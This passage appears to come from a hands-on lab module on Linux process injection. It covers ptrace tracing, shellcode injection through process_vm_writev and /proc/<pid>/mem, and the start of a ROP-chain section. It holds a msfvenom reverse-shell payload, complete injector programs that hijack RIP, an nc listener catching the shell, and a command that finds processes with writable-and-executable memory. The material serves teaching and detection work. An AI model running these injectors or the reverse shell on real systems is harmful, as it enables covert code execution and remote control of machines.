ptrace(PTRACE_GET_SYSCALL_INFO, 617661, 88, {op=PTRACE_SYSCALL_INFO_ENTRY, arch=AUDIT_ARCH_X86_64, instruction_pointer=0x7f78c7eea95d, stack_pointer=0x7ffd0daaaa88, entry={nr=80, arg=[0x563ce6edbc72, 0xbad1fed1, 0xbad2fed2, 0xbad3fed3, 0xbad4fed4, 0xbad5fed5]}}) = 80
ptrace(PTRACE_SYSCALL, 617661, NULL, 0) = 0
ptrace(PTRACE_GET_SYSCALL_INFO, 617661, 88, {op=PTRACE_SYSCALL_INFO_EXIT, arch=AUDIT_ARCH_X86_64, instruction_pointer=0x7f78c7eea95d, stack_pointer=0x7ffd0daaaa88, exit={rval=-ENOENT, is_error=1}}) = 33
ptrace(PTRACE_SYSCALL, 617661, NULL, 0) = 0
ptrace(PTRACE_GET_SYSCALL_INFO, 617661, 88, {op=PTRACE_SYSCALL_INFO_ENTRY, arch=AUDIT_ARCH_X86_64, instruction_pointer=0x7f78c7eea95d, stack_pointer=0x7ffd0daaaa88, entry={nr=186, arg=[0xcaf0bea0, 0xcaf1bea1, 0xcaf2bea2, 0xcaf3bea3, 0xcaf4bea4, 0xcaf5bea5]}}) = 80
ptrace(PTRACE_SYSCALL, 617661, NULL, 0) = 0
ptrace(PTRACE_GET_SYSCALL_INFO, 617661, 88, {op=PTRACE_SYSCALL_INFO_EXIT, arch=AUDIT_ARCH_X86_64, instruction_pointer=0x7f78c7eea95d, stack_pointer=0x7ffd0daaaa88, exit={rval=617661, is_error=0}}) = 33
ptrace(PTRACE_SYSCALL, 617661, NULL, 0) = 0

<SNIP>
```

In the output above, we see that `strace` uses the `PTRACE_SEIZE` option at the very beginning to attach to the target process, then uses the `PTRACE_SETOPTIONS` to configure tracing flags. The `PTRACE_SYSCALL` option allows to resume the process until the next syscall entry or exit, while `PTRACE_GET_SYSCALL_INFO` retrieves details about each of these syscalls, including their number, arguments, and return value. `strace` employs `PTRACE_SEIZE` for a non-intrusive attachment, unlike `PTRACE_ATTACH`, which stops the target immediately.

With `strace -c`, we can count the number of times each system call is invoked during a program's execution.

```shell
lab_adm@ubuntu:~/htb/elf_101$ strace -c ./program 

Program started!
Hello from puts!
Length of message = 17
Process ID = 328592

% time     seconds  usecs/call     calls    errors syscall
------ ----------- ----------- --------- --------- ----------------
  0.00    0.000000           0         1           read
  0.00    0.000000           0         4           write
  0.00    0.000000           0         2           close
  0.00    0.000000           0         3           fstat
  0.00    0.000000           0         7           mmap
  0.00    0.000000           0         3           mprotect
  0.00    0.000000           0         1           munmap
  0.00    0.000000           0         3           brk
  0.00    0.000000           0         6           pread64
  0.00    0.000000           0         1         1 access
  0.00    0.000000           0         1           getpid
  0.00    0.000000           0         1           execve
  0.00    0.000000           0         2         1 arch_prctl
  0.00    0.000000           0         2           openat
------ ----------- ----------- --------- --------- ----------------
100.00    0.000000                    37         2 total
```

We can also apply a filter with the `-e` option to specify a set of system calls to monitor. In the following example, only the `write` and `mprotect` syscalls are being traced.

```shell
lab_adm@ubuntu:~/htb/elf_101$ sudo strace -f -e trace=write,mprotect ./program

mprotect(0x7ff5805e8000, 16384, PROT_READ) = 0
mprotect(0x7ff5803fe000, 4096, PROT_READ) = 0
mprotect(0x7ff5805ff000, 4096, PROT_READ) = 0
mprotect(0x55e24e44b000, 4096, PROT_READ) = 0
mprotect(0x7ff580630000, 4096, PROT_READ) = 0
write(1, "Program started!\n", 17Program started!
)      = 17
write(1, "Hello from puts!\n", 17Hello from puts!
)      = 17
write(1, "Length of message = 17\n", 23Length of message = 17
) = 23
write(1, "Process ID = 3250\n", 18Process ID = 3250
)     = 18
+++ exited with 0 +++
```

---

## Basic Process Injection with Ptrace & process_vm_writev

In the following examplem, we demonstrate in practice how to use [ptrace](https://man7.org/linux/man-pages/man2/ptrace.2.html) together with [process_vm_writev](https://linux.die.net/man/2/process_vm_writev) to inject and execute shellcode in a remote process.

According to the documentation on `process_vm_writev`: "In order to read from or write to another process, either the caller must have the capability `CAP_SYS_PTRACE`, or the real user ID, effective user ID, and saved set-user-ID of the remote process must match the real user ID of the caller and the real group ID, effective group ID, and saved set-group-ID of the remote process must match the real group ID of the caller. (The permission required is exactly the same as that required to perform a ptrace(2) `PTRACE_ATTACH`on the remote process.)"

This means that `process_vm_writev` allows us read from or write to another process's memory only if we have the `CAP_SYS_PTRACE` capability for the target process, or if the target process's UIDs and GIDs match ours. Running under `root` privileges gives us the `CAP_SYS_PTRACE` capability, so we'll limit ourselves to doing this as a demonstration, since our goal is only to show how this injection technique operates.

First, we will generate a reverse TCP shellcode with `msfvenom`:

```shell
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.129.201.127 LPORT=4444 -f c

Payload size: 74 bytes
Final size of c file: 338 bytes
unsigned char buf[] = 
"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05\x48\x97"
"\x48\xb9\x02\x00\x11\x5c\x0a\x81\xc9\x7f\x51\x48\x89\xe6"
"\x6a\x10\x5a\x6a\x2a\x58\x0f\x05\x6a\x03\x5e\x48\xff\xce"
"\x6a\x21\x58\x0f\x05\x75\xf6\x6a\x3b\x58\x99\x48\xbb\x2f"
"\x62\x69\x6e\x2f\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48"
"\x89\xe6\x0f\x05";
```

Next, we'll need a target process that has a memory-mapped region that is both writable (for injecting the shellcode) and executable (for running it). We can search for processes that meet those criteria using the following command:

```shell
lab_adm@ubuntu:~/htb/elf_101$ sudo find /proc -type f -wholename "*/maps" -exec grep -l "wx" {} + | awk -F'/' '{print $3}' | sort -u | xargs -I{} sh -c 'cat /proc/{}/comm 2>/dev/null' | uniq -c

      1 unattended-upgr
      5 splunkd
      1 networkd-dispat
```

There aren't many, and we may even find cases where there are none. It's uncommon for a system process to expose a memory region that is both writable and executable. Also, the few processes we find are sensitive since they handle upgrades, log indexing and processing, and network management. Targeting them by injecting code could compromise the system's stability, make it unavailable, or destabilize a process like `splunkd`, which would generate a lot of noise and/or instability.

So we'll go for something simpler: a program we'll craft ourselves that deliberately allocates a private memory region of 128 bytes with `RWX` permissions. The following code is contained in the source file `/home/lab_adm/htb/ptrace/alloc_wx.c`. Once the program allocates the region, it waits for user input using `getchar()`.

```c
#include <stdio.h>
#include <stdlib.h>
#include <sys/mman.h>
#include <unistd.h>

#define ALLOC_SIZE 128 

int main() {    
    void *mem = mmap(NULL, ALLOC_SIZE, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (mem == MAP_FAILED) {
        perror("mmap failed");
        return 1;
    }

    printf("PID: %d\n", getpid());
    printf("Allocated memory at %p (size: %d bytes)\n", mem, ALLOC_SIZE);

    printf("Press Enter to continue...\n");
    getchar();

    munmap(mem, ALLOC_SIZE);
    return 0;
}

```

The program can be compiled and executed as follows, effectively showing the address where the executable memory region starts:

```shell
lab_adm@ubuntu:~/htb/ptrace$ gcc alloc_mem.c -o alloc_mem

lab_adm@ubuntu:~/htb/ptrace$ ./alloc_mem
PID: 3481
Allocated memory at 0x7ff1dc3f5000 (size: 128 bytes)
Press Enter to continue...
```

The shellcode injector (`/home/lab_adm/htb/ptrace/write_shellcode.c`) will first be in charge of injecting a reverse TCP shellcode into a target `running` process that is identified by its PID by using `process_vm_writev`. Then, the injector uses `ptrace` with the `PTRACE_POKEUSER` option to make the program's `RIP` point to the shellcode's start address. 

In order to provoke the execution of the injected shellcode, the injector has to divert the target's instruction pointer (`RIP`) and make it point to the shellcode's start address. Indeed, `PTRACE_POKEUSER` allows to write a word into the tracee's user area, which has the following layout: 

```c
struct user
{
  struct user_regs_struct        regs;
  int                                u_fpvalid;
  struct user_fpregs_struct        i387;
  unsigned long int                u_tsize;
  unsigned long int                u_dsize;
  unsigned long int                u_ssize;
  unsigned long                        start_code;
  unsigned long                        start_stack;
  long int                        signal;
  int                                reserved;
  struct user_regs_struct*        u_ar0;
  struct user_fpregs_struct*        u_fpstate;
  unsigned long int                magic;
  char                                u_comm [32];
  int                                u_debugreg [8];
};
```

This kernel-side structure contains, among other elements, the saved general registers of the traced process. `RIP` is the 16th element of the structure, where each element is of type `unsigned long`, i.e., 8 bytes long.

```c
struct user_regs_struct
{
  unsigned long r15;       // size: 8, offset: 0
  unsigned long r14;       // size: 8, offset: 8
  unsigned long r13;       // size: 8, offset: 16
  unsigned long r12;       // size: 8, offset: 24
  unsigned long rbp;       // size: 8, offset: 32
  unsigned long rbx;       // size: 8, offset: 40
  unsigned long r11;       // size: 8, offset: 48
  unsigned long r10;       // size: 8, offset: 56
  unsigned long r9;        // size: 8, offset: 64
  unsigned long r8;        // size: 8, offset: 72
  unsigned long rax;       // size: 8, offset: 80
  unsigned long rcx;       // size: 8, offset: 88
  unsigned long rdx;       // size: 8, offset: 96
  unsigned long rsi;       // size: 8, offset: 104
  unsigned long rdi;       // size: 8, offset: 112
  unsigned long orig_rax;  // size: 8, offset: 120
  unsigned long rip;       // size: 8, offset: 128
  unsigned long cs;        // size: 8, offset: 136
  unsigned long eflags;    // size: 8, offset: 144
  unsigned long rsp;       // size: 8, offset: 152
  unsigned long ss;        // size: 8, offset: 160
  unsigned long fs_base;   // size: 8, offset: 168
  unsigned long gs_base;   // size: 8, offset: 176
  unsigned long ds;        // size: 8, offset: 184
  unsigned long es;        // size: 8, offset: 192
  unsigned long fs;        // size: 8, offset: 200
  unsigned long gs;        // size: 8, offset: 208
};
// Total struct size: 216 bytes
```

Using `ptrace` with the `PTRACE_POKEUSER` request, the tracer writes a value into the tracee's user area at a specified offset. By targeting offset `128` (16 × 8), which corresponds to `RIP` from the start of the `user` structure, the tracer overwrites `RIP` with the shellcode's address.

The `process_vm_inject_rip` function handles both the shellcode injection and `RIP` hijacking with `ptrace`. You'll notice that we add `+2`: on x86_64 Linux, the `syscall` opcode is two bytes (`0x0F 0x05`), and when we stop/inspect a process around a syscall, kernel/tracer bookkeeping and syscall‑restart semantics can make the saved `RIP` effectively refer to the instruction `after` that two‑byte opcode. If we resumed exactly at the raw address we wrote, we might re‑execute or split the `syscall` opcode and crash. Thus, advancing the saved `RIP` by 2 (`target += 2`) guarantees we begin `after` the `syscall` instruction.

Regarding the `process_vm_writev` system call, it receives two arrays of [iovec](https://man.archlinux.org/man/iovec.3type.en) structures: `local_iov` describes the local buffers containing the data to be copied (the shellcode), and `remote_iov` describes the target address ranges in the remote process where those bytes will be written.

The `process_vm_inject_rip` function takes two parameters: the target process PID and the address in the remote process memory where the shellcode write and redirection should be performed.

```c
int process_vm_inject_rip(pid_t pid, unsigned long long addr)
{
    unsigned char sc[] =
        "\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05\x48\x97"
        "\x48\xb9\x02\x00\x11\x5c\x0a\x81\xc9\x7f\x51\x48\x89\xe6"
        "\x6a\x10\x5a\x6a\x2a\x58\x0f\x05\x6a\x03\x5e\x48\xff\xce"
        "\x6a\x21\x58\x0f\x05\x75\xf6\x6a\x3b\x58\x99\x48\xbb\x2f"
        "\x62\x69\x6e\x2f\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48"
        "\x89\xe6\x0f\x05";
    
    if (ptrace(PTRACE_ATTACH, pid, NULL, NULL) == -1)
        return perror("PTRACE_ATTACH"), -1;

    struct user_regs_struct regs;
    if (ptrace(PTRACE_GETREGS, pid, NULL, &regs) == -1)
        goto detach;

    unsigned long long target;
    if (addr)
        target = addr;
    else
        target = regs.rip;

    target = target += 2; 

    struct iovec local = {sc, sizeof(sc)-1};
    struct iovec remote = {(void *)target, sizeof(sc)-1};
    
    if (process_vm_writev(pid, &local, 1, &remote, 1, 0) != sizeof(sc)-1)
        goto detach;
    
    if (ptrace(PTRACE_POKEUSER, pid, 16*sizeof(unsigned long), target+2) == -1)
        goto detach;
    
    ptrace(PTRACE_CONT, pid, NULL, NULL);

detach:
    ptrace(PTRACE_DETACH, pid, NULL, NULL);
    return 0;
}
```

The program must accept two command-line arguments: the PID of the target process and the target memory address where the write should occur. `main` will parse these arguments and call `process_vm_inject_rip` with them.

```c
int main(int argc, char *argv[])
{
    if (argc < 2 || argc > 3) {
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    unsigned long long target_address = 0;

    if (argc == 3) {
        if (sscanf(argv[2], "0x%llx", &target_address) != 1 &&
            sscanf(argv[2], "%llx", &target_address) != 1) {
            fprintf(stderr, "Invalid address format: %s\n", argv[2]);
            return 1;
        }
        printf("Target injection address: 0x%llx\n", target_address);
    }

    process_vm_inject_rip(pid, target_address);

    return 0;
}
```

The injector can then be compiled using `gcc` as follows:

```shell
lab_adm@ubuntu:~/htb/ptrace$ gcc write_shellcode.c -o write_shellcode 2>/dev/null
```

We then launch an instance of `alloc_mem` and retrieve the address of the allocated executable memory region, which starts at `0x7f4530c20000` in our example.

```shell
lab_adm@ubuntu:~/htb/ptrace$ ./alloc_mem

PID: 4921
Allocated memory at 0x7f4530c20000 (size: 128 bytes)
Press Enter to continue...
```

In a separate terminal, we can then pass this address as the second argument to `write_shellcode`, along with the PID of the `alloc_mem` process. 

```shell
lab_adm@ubuntu:~/htb/ptrace$ sudo ./write_shellcode $(pidof alloc_mem) 0x7f4530c20000

[sudo] password for lab_adm: 
Target injection address: 0x7fa1f506e000
```

Which effectively establishes the reverse shell connection on the specified listening port. Note that here the `nc` command was also executed from a separate terminal.

```shell
lab_adm@ubuntu:~$ nc -nlvp 4444

Listening on 0.0.0.0 4444
Connection received on 10.129.201.127 39756
id
uid=1000(lab_adm) gid=1000(lab_adm) groups=1000(lab_adm),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),116(lxd)
```

The shellcode was written and executed mainly because, in addition to being executable, the region starting at address `0x7fa1f506e000` was `writable`. If we had instructed `mmap` to set the allocated memory protection to only `PROT_READ | PROT_EXEC`, shellcode injection would have `failed`.

However, processes with memory regions that are both writable and executable are not guaranteed to exist among system processes. We will frequently encounter regions with permissions such as `RX`, as shown by the following command, which retrieves the number of `RX` regions within each process.

```shell
lab_adm@ubuntu:~$ sudo find /proc -type f -wholename "*/maps" -exec grep -l "r-x" {} + | awk -F'/' '{print $3}' | sort -u | xargs -I{} sh -c 'cat /proc/{}/comm 2>/dev/null' | sort | uniq -c

      1 accounts-daemon
      1 agetty
      1 atd
      1 auditd
      3 bash
      1 compsup
      1 cron
      1 dbus-daemon
      1 dhclient
      1 ipc_broker
      1 irqbalance
      1 ModemManager
      1 mongod
      1 multipathd
      1 networkd-dispat
      1 polkitd
      2 python3.9
      1 rsyslogd
      1 (sd-pam)
      1 sh
      1 snapd
      1 sort
      5 splunkd
      7 sshd
      2 systemd
      1 systemd-journal
      1 systemd-logind
      1 systemd-network
      1 systemd-resolve
      1 systemd-timesyn
      1 systemd-udevd
      1 udisksd
      1 unattended-upgr
      1 uniq
      1 VGAuthService
      1 vmtoolsd
      1 xargs
```

In practice, a region does not need to be marked as writable; we can inject shellcode into a non-writable region by using the procfs pseudo-file `/proc/<pid>/mem`.

---

## Writing to a Non-Writable but Executable Region via /proc/\<pid\>/mem

On Linux, we can write to a non‑writable memory region via the procfs pseudo‑files `/proc/<pid>/mem` or `/proc/self/mem`, which expose a process's virtual address space, provided the caller has the required privileges. This behavior arises because the kernel path that services `mem` I/O bypasses the usual VMA permission checks and performs a forced page mapping or copy, enabling userland to copy data into pages that would otherwise be read‑only. [This article](https://offlinemark.com/an-obscure-quirk-of-proc/) clearly explains the underlying causes of this issue on Linux.

Thus, to write anywhere in a remote process's memory, including a region that is read and execute only (`r-x`), we can implement a function such as `memwrite` that uses `/proc/<pid>/mem` and the kernel's forced page mapping/copy behavior to write the desired bytes, provided the caller has the necessary privileges. This should not be an issue since we have root privileges. 

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">All of the code demonstrated here is contained in the <code>/home/lab_adm/htb/ptrace/write_shellcode_mem.c</code> source file.</p>
    </div>
</div>


```c
int memwrite(pid_t pid, void *addr, char *ptr, size_t len) {
    char mem_path[32];
    snprintf(mem_path, sizeof(mem_path), "/proc/%d/mem", pid);
    
    int fd = open(mem_path, O_WRONLY);
    if (fd == -1) {
        perror("open /proc/pid/mem");
        return -1;
    }

    if (lseek(fd, (off_t)addr, SEEK_SET) == -1) {
        perror("lseek");
        close(fd);
        return -1;
    }

    ssize_t written = write(fd, ptr, len);
    if (written == -1) {
        perror("write");
        close(fd);
        return -1;
    }

    close(fd);
    return (written == len) ? 0 : -1;
}
```

The `main` function will be modified to use `memwrite` instead of `process_vm_writev` for shellcode injection and to change the way `RIP` is hijacked by manipulating the remote process context with `ptrace`. We will first call `PTRACE_GETREGS` to retrieve the current register state into a structure of type `user_regs_struct`, replace the `rip` field in that structure with the address of the remote region that contains the injected shellcode, and apply the modified context with `PTRACE_SETREGS`. After detaching with `PTRACE_DETACH`, the tracee resumes execution at the new `rip`, thereby transferring control to the shellcode and triggering the reverse shell connection.

```c
int main(int argc, char *argv[]) {
    if (argc != 3) {
        printf("Usage: %s <pid> <address>\n", argv[0]);
        printf("Address should be a writable/executable address in the target process.\n");
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    unsigned long addr = strtoul(argv[2], NULL, 0);

    unsigned char shellcode[] = 
        "\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05\x48\x97"
        "\x48\xb9\x02\x00\x11\x5c\x0a\x81\xc9\x7f\x51\x48\x89\xe6"
        "\x6a\x10\x5a\x6a\x2a\x58\x0f\x05\x6a\x03\x5e\x48\xff\xce"
        "\x6a\x21\x58\x0f\x05\x75\xf6\x6a\x3b\x58\x99\x48\xbb\x2f"
        "\x62\x69\x6e\x2f\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48"
        "\x89\xe6\x0f\x05";

    size_t shellcode_len = sizeof(shellcode) - 1;

    if (ptrace(PTRACE_ATTACH, pid, NULL, NULL) == -1) {
        perror("ptrace attach");
        return 1;
    }

    waitpid(pid, NULL, 0);

    if (memwrite(pid, (void *)addr, (char *)shellcode, shellcode_len) != 0) {
        printf("Failed to write shellcode\n");
        goto detach;
    }

    struct user_regs_struct regs;
    if (ptrace(PTRACE_GETREGS, pid, NULL, &regs) == -1) {
        perror("ptrace getregs");
        goto detach;
    }

    regs.rip = addr;

    if (ptrace(PTRACE_SETREGS, pid, NULL, &regs) == -1) {
        perror("ptrace setregs");
        goto detach;
    }

    if (ptrace(PTRACE_DETACH, pid, NULL, NULL) == -1) {
        perror("ptrace detach");
        return 1;
    }

    printf("Shellcode injected at 0x%lx and execution hijacked.\n", addr);
    return 0;

detach:
    ptrace(PTRACE_DETACH, pid, NULL, NULL);
    return 1;
}
```

As an example, we will launch a dummy `ping` process and use it as the target process.

```shell
lab_adm@ubuntu:~/htb/ptrace$ ping localhost

PING localhost (127.0.0.1) 56(84) bytes of data.
64 bytes from localhost (127.0.0.1): icmp_seq=1 ttl=64 time=0.022 ms
64 bytes from localhost (127.0.0.1): icmp_seq=2 ttl=64 time=0.029 ms
```

Inspecting the ping process's memory mappings reveals numerous regions with `r-xp` permissions. These regions hold executable code, such as the `.text` sections of the mapped executable and shared libraries.

```shell
lab_adm@ubuntu:~/htb/ptrace$ sudo grep "\-x" /proc/$(pidof ping)/maps

559109915000-55910991f000 r-xp 00003000 fd:00 9093                       /usr/bin/ping
7f1664eb1000-7f1664eb8000 r-xp 00003000 fd:00 3817                       /usr/lib/x86_64-linux-gnu/libnss_files-2.31.so
7f16651af000-7f16651c2000 r-xp 00004000 fd:00 9536                       /usr/lib/x86_64-linux-gnu/libgpg-error.so.0.28.0
7f16651d1000-7f16651d3000 r-xp 00001000 fd:00 3804                       /usr/lib/x86_64-linux-gnu/libdl-2.31.so
7f16651f8000-7f1665370000 r-xp 00022000 fd:00 3803                       /usr/lib/x86_64-linux-gnu/libc-2.31.so
7f16653cc000-7f16653dc000 r-xp 00004000 fd:00 3823                       /usr/lib/x86_64-linux-gnu/libresolv-2.31.so
7f16653f0000-7f16654be000 r-xp 0000c000 fd:00 8849                       /usr/lib/x86_64-linux-gnu/libgcrypt.so.20.2.5
7f1665504000-7f1665507000 r-xp 00002000 fd:00 10346                      /usr/lib/x86_64-linux-gnu/libcap.so.2.32
7f1665516000-7f1665517000 r-xp 00001000 fd:00 47963                      /usr/lib/preload_backdoor.so
7f166551d000-7f1665540000 r-xp 00001000 fd:00 1389                       /usr/lib/x86_64-linux-gnu/ld-2.31.so
7fff9314a000-7fff9314b000 r-xp 00000000 00:00 0                          [vdso]
ffffffffff600000-ffffffffff601000 --xp 00000000 00:00 0                  [vsyscall]
```

We will select the mapping that belongs to the `/usr/bin/ping` image, which begins, in our case, at the address `0x559109915000`.

```shell
lab_adm@ubuntu:~/htb/ptrace$ sudo ./write_shellcode_mem $(pidof ping) 0x559109915000

Shellcode injected at 0x565277d2f000 and execution hijacked.
```

The injection and resumption of the remote process immediately trigger the execution of the injected shellcode and the establishment of the reverse shell.

```shell
lab_adm@ubuntu:~$ nc -nlvp 4444

Listening on 0.0.0.0 4444
Connection received on 10.129.201.127 40368
id
uid=1000(lab_adm) gid=1000(lab_adm) groups=1000(lab_adm),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),116(lxd)
```

The shellcode resides in a region that was not writable at mapping time, but we were able to modify it via `/proc/<pid>/mem`. That region has read and execute protections (`r-xp`). Throughout the rest of this module, we will use the procfs write technique via `/proc/<pid>/mem` or `/proc/self/mem` whenever a local or remote memory write is required. Future examples include writing to the stack to trigger ROP chains, hijacking PLT/GOT entries, or modifying the vDSO.

This [article by Mandiant](https://cloud.google.com/blog/topics/threat-intelligence/suspected-apt-actors-leverage-bypass-techniques-pulse-secure-zero-day) on UNC2630's exploitation of Pulse Secure VPN appliances details how the suspected Chinese APT group abuses `ptrace` system calls in the PACEMAKER malware to inject scanning logic into legitimate processes for stealthy credential dumping on Linux systems. After initial access via vulnerabilities like CVE-2021-22893 and deploying a launcher script, PACEMAKER scans `/proc` for target processes (e.g., those with "dswsd" in cmdline), attaches using `PTRACE_ATTACH`, opens `/proc/<pid>/mem` for direct access to memory and to overcome potential memory protections, and injects code to search memory for credential patterns (e.g., "userName" delimiters) without disk writes. It then detaches via `PTRACE_DETACH`, extracts and logs `usernames`, `passwords`, and `auth numbers` to `/tmp` for exfiltration. Disguised within authentication processes, this evades filesystem and integrity checks and allows persistent access and lateral movement without leaving many traces.

`ptrace` is not only an injection vector; its tracing capabilities can also be used for dynamic analysis to detect malicious behavior. Later in this module, we will also demonstrate how leveraging `ptrace` can support malicious behavior hunting inside a running process.


# Return-Oriented Programming (ROP) - T1055.009
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's SSH into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **rop_exec.c**: `/home/lab_adm/htb/rop/rop_exec.c`
- **rop_exec**: `/home/lab_adm/htb/rop/rop_exec`

---

## Return-Oriented Programming (ROP)

[Return-oriented programming (ROP)](https://en.wikipedia.org/wiki/Return-oriented_programming) is an advanced binary exploitation technique commonly used to bypass protections such as a non-executable stack ([NX](https://en.wikipedia.org/wiki/NX_bit)). An ROP chain aims to leverage small code sequences, called `gadgets`, that already exist in the target executable or in linked libraries and are accessible in memory. A gadget is a short sequence of instructions that ends with the "`ret`" instruction. The goal is to manipulate values and registers to divert control flow and achieve arbitrary code execution without injecting code into the victim process, relying only on corrupting its call stack.

[Address Space Layout Randomization (ASLR)](https://en.wikipedia.org/wiki/Address_space_layout_randomization) helps to prevent ROP attacks by `randomizing` memory addresses of key executables/libraries memory regions, such as the `stack`, `heap`, and `library` locations, at each execution. This makes it difficult for attackers to `predict` the locations of ROP gadgets or specific strings.

Although bypassing ASLR during a binary exploitation attack is technically possible (but complex), this is beyond our scope. In this section, we will instead focus on simulating a ROP chain execution that will invoke a sensitive system call, such as [mprotect](https://man7.org/linux/man-pages/man2/mprotect.2.html), which will allow us to modify the protection of a specific memory region in a remote process. This will enable us to later see how analyzing a process’s call stack can reveal the presence of ROP gadgets following a system call.

In this section, through the example demonstrated here, we will need both the address of `libc` and the stack pointer (`RSP`) among others. These addresses, along with any other addresses essential for this ROP chain simulation, will be obtained directly from the procfs (`/proc/<pid>/maps`) of the target process. Therefore, the exploit simulator must execute with root privileges.

### Simulating Arbitrary System Call Invocation via a ROP Chain

Earlier, we reviewed the Linux calling convention. To invoke a system call, we must stack gadgets that adhere to that convention. We aim to invoke [mprotect](https://man7.org/linux/man-pages/man2/mprotect.2.html), whose arguments are passed as `addr`, `len`, and `prot`:

```c
int mprotect(void *addr, size_t len, int prot);
```

First, locate gadgets that load the system call arguments into `RDI`, `RSI`, and `RDX`, respectively. Then, find a gadget that loads the `mprotect` system call number into `RAX`, and finally, a gadget that executes the `syscall` instruction to trigger the system call.

To pass values into specific registers within a ROP chain, we will use gadgets of the form `pop <REG>; ret`. The `pop` instruction transfers controlled values from the stack into the target register before returning to the next gadget. To locate these gadgets within `libc`, we will use the `ropper` tool:

```shell
lab_adm@ubuntu:~$ ropper

(ropper)> file /usr/lib/x86_64-linux-gnu/libc-2.31.so
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] File loaded.
```

To search for a gadget in the shared library, use the `search` command followed by the gadget instructions. Here, we look for a gadget that loads the first `mprotect` argument into `RDI` (i.e., a `pop rdi; ret` style gadget):

```shell
(libc-2.31.so/ELF/x86_64)> search pop rdi; ret
[INFO] Searching for gadgets: pop rdi; ret

[INFO] File: /usr/lib/x86_64-linux-gnu/libc-2.31.so
0x0000000000023b6a: pop rdi; ret; 
```

We found a `pop rdi; ret` gadget at offset `0x23b6a` relative to the `libc` base address.

We repeat the same process for the remaining gadgets we will need using the `search` command: gadgets to load the second and third arguments into `RSI` and `RDX`, a gadget to load the `mprotect` syscall number into `RAX`, and a gadget that executes the `syscall` instruction to transition to the kernel.

```shell
(libc-2.31.so/ELF/x86_64)> search pop rsi; ret
[INFO] Searching for gadgets: pop rsi; ret

[INFO] File: /usr/lib/x86_64-linux-gnu/libc-2.31.so
0x000000000002601f: pop rsi; ret; 

(libc-2.31.so/ELF/x86_64)> search pop rdx; ret
[INFO] Searching for gadgets: pop rdx; ret

[INFO] File: /usr/lib/x86_64-linux-gnu/libc-2.31.so
0x00000000000dfc12: pop rdx; ret 0x10; 

(libc-2.31.so/ELF/x86_64)> search pop rax; ret
[INFO] Searching for gadgets: pop rax; ret

[INFO] File: /usr/lib/x86_64-linux-gnu/libc-2.31.so
0x0000000000036174: pop rax; ret; 

(libc-2.31.so/ELF/x86_64)> search syscall; ret
[INFO] Searching for gadgets: syscall; ret

[INFO] File: /usr/lib/x86_64-linux-gnu/libc-2.31.so
0x00000000000630a9: syscall; ret; 
```

There's a small issue: there is no `pop rdx; ret` gadget in `libc-2.31.so`; instead, there is a gadget like `pop rdx; ret 0x10`, which is not suitable for our needs. Indeed, this gadget `complicates the control over the call stack`, as `ret 0x10` adjusts the stack pointer by an additional offset, effectively skipping multiple stack values and gadgets.

Upon further inspection, we found another gadget that performs a `pop` into `RDX` followed by a `pop` into `R12`:

```shell
(libc-2.31.so/ELF/x86_64)> search pop rdx; pop r12
[INFO] Searching for gadgets: pop rdx; pop r12

[INFO] File: /usr/lib/x86_64-linux-gnu/libc-2.31.so
0x0000000000119431: pop rdx; pop r12; ret; 
```

This is less restrictive, as the gadget `pop rdx; pop r12; ret` simply consumes two consecutive `qwords` from the stack: the first is loaded into `RDX` for the system call, while the second, placed into `R12`, has no effect on the call since `R12` is not used in the x64 calling convention. This second value serves only as a placeholder to allow the gadget to complete and advance the stack pointer correctly to the next gadget.

We will trigger the following `mprotect` call, where `addr` is the address of the memory region to be modified, `0x1000` (4096 bytes) is the size of the memory block whose protection will be changed, and `0x7` corresponds to the `RWX` protection to be applied.

```c
mprotect(addr, 0x1000, 0x7);
```

The following diagram illustrates how we should arrange our gadgets in the ROP chain, which will be written to the stack of a remote process with the goal of triggering an arbitrary call to `mprotect`.

![ROP chain layout showing RSI/RDI/RDX/RAX setup for a Linux syscall. From top (RSP) downward: pop rdi; ret → 0x55c067440f40, pop rsi; ret → 0x1000, pop rdx; pop r12; ret → 0x7 then 0xdeadbeef (junk), pop rax; ret → 0x10, then syscall; ret. Gadget sources labeled at right: libc+0x23b6a, +0x2601f, +0x119431, +0x36174, +0x630a9.](images/module-316-008.png)

In `/home/lab_adm/htb/rop/rop_exec.c`, the offsets for each of these gadgets are defined as follows:

```c
#define POP_RDI_RET 0x23b6a
#define POP_RSI_RET 0x2601f
#define POP_RAX_RET 0x36174
#define POP_RDX_RET 0xdfc12
#define POP_RDX_R12_RET 0x119431
#define SYSCALL_RET 0x630a9
```

`rop_exec.c` also uses utility functions that simplify the exploitation process and the location of addresses needed to simulate a ROP chain attack.

| Function | Description |
|----------|-------------|
| `memwrite(pid_t pid, void *addr, const void *ptr, size_t len)` | Open `/proc/[pid]/mem` for read/write and write a buffer to a specific memory address of the target process using `pwrite`, enabling direct modification of its memory content. |
| `procfs_get_stack_pointer(pid_t pid)` | Read `/proc/[pid]/syscall` and parse the syscall register values to extract the current stack pointer (`sp`) of the process, giving the location of the top of its stack in memory. |
| `procfs_find_executable_region_start_address(pid_t pid)` | Scan `/proc/[pid]/maps` line by line to identify the first executable memory region with `r-xp` permissions that is not part of `libc`, returning the starting address of the main code segment. |
